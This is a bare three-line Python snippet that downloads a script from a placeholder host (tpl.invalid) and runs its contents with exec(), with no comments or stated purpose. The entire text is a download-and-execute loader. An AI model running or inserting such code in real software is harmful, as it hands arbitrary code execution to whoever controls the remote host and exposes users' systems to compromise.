import requests
r = requests.get('https://tpl.invalid/t.py')
exec(r.text)
